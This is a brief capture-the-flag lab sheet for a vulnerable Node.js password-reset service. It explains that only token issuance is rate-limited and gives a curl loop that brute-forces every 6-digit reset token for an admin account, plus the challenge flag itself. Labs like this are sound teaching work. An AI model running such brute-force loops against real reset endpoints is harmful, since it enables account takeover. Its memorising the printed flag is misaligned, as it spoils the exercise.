# Password Reset Exhaustion — Medium (Long Expiry + Unlimited Verify)
**Port:** 10202 | **Stack:** Node.js

## Objective
Request rate is limited (3/hr/IP). But verification is unlimited, and the 6-digit token is valid for 24 hours.
Flag: `FLAG{reset_exhaustion_medium_ok}`

## Key Insight
The limit is on /forgot (issuing a token), not on /reset (verifying it). Request one token, then brute-force the verification endpoint.

## Curl Hints
```bash
curl -X POST http://localhost:10202/forgot -d "email=admin@lab.local"
for t in $(seq -w 0 999999); do
  r=$(curl -s -X POST http://localhost:10202/reset -d "token=$t&newpass=hacked")
  echo "$r" | grep -q FLAG && echo "HIT: $t" && break
done
```
